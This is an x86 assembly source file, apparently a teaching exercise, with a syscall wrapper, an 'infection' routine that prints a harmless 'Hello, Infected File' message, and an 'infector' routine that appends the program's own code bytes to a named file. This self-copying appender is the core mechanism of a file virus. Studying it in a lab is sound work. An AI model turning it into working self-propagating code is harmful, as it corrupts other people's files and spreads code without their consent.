; ===============================
; start.s — clean version
; ===============================

; -------- syscall numbers --------
%define SYS_EXIT    1
%define SYS_WRITE   4
%define SYS_OPEN    5
%define SYS_CLOSE   6

; -------- open flags --------
%define O_WRONLY    1
%define O_APPEND    1024

; -------- file descriptors ------
%define STDOUT      1

section .text
global _start
global system_call
global infection
global infector
extern main

; ----------------------------------
; Program entry point
; ----------------------------------
_start:
    pop     ecx             ; ecx = argc
    mov     esi, esp        ; esi = argv

    ; compute envp = argv + argc + 1
    mov     eax, ecx
    shl     eax, 2
    add     eax, esi
    add     eax, 4

    push    eax             ; envp
    push    esi             ; argv
    push    ecx             ; argc
    call    main

    mov     ebx, eax
    mov     eax, SYS_EXIT
    int     0x80

; ----------------------------------
; system_call(int num, int arg1, int arg2, int arg3)
; ----------------------------------
system_call:
    push    ebp
    mov     ebp, esp

    push    ebx
    push    ecx
    push    edx
    push    esi
    push    edi

    mov     eax, [ebp+8]     ; syscall number
    mov     ebx, [ebp+12]    ; arg1
    mov     ecx, [ebp+16]    ; arg2
    mov     edx, [ebp+20]    ; arg3
    int     0x80             ; eax = return value

    pop     edi
    pop     esi
    pop     edx
    pop     ecx
    pop     ebx

    pop     ebp
    ret                      ; eax preserved ✔


code_start:
; ----------------------------------
; infection(): print payload marker
; ----------------------------------
infection:
    mov     eax, SYS_WRITE
    mov     ebx, STDOUT
    mov     ecx, msg
    mov     edx, msg_len
    int     0x80
    ret

msg:
    db "Hello, Infected File", 10
msg_len equ $ - msg


; ----------------------------------
; infector(char *filename)
; ----------------------------------
infector:
    push    ebp
    mov     ebp, esp

    push    ebx
    push    esi
    push    edi

    ; open(filename, O_WRONLY | O_APPEND)
    mov     ebx, [ebp+8]
    mov     eax, SYS_OPEN
    mov     ecx, O_WRONLY | O_APPEND
    int     0x80

    test    eax, eax
    js      .cleanup

    mov     ebx, eax
    mov     eax, SYS_WRITE
    mov     ecx, code_start
    mov     edx, code_end - code_start
    int     0x80

    mov     eax, SYS_CLOSE
    int     0x80

.cleanup:
    pop     edi
    pop     esi
    pop     ebx
    pop     ebp
    ret


.done:
    pop     ebp
    ret

code_end:


; ----------------------------------
; Payload (pure data, safe)
; ----------------------------------
section .data
payload:
    db "Hello, Infected File", 10
payload_len equ $ - payload

; ----------------------------------
; Non-executable stack note
; ----------------------------------
section .note.GNU-stack noalloc noexec nowrite progbits
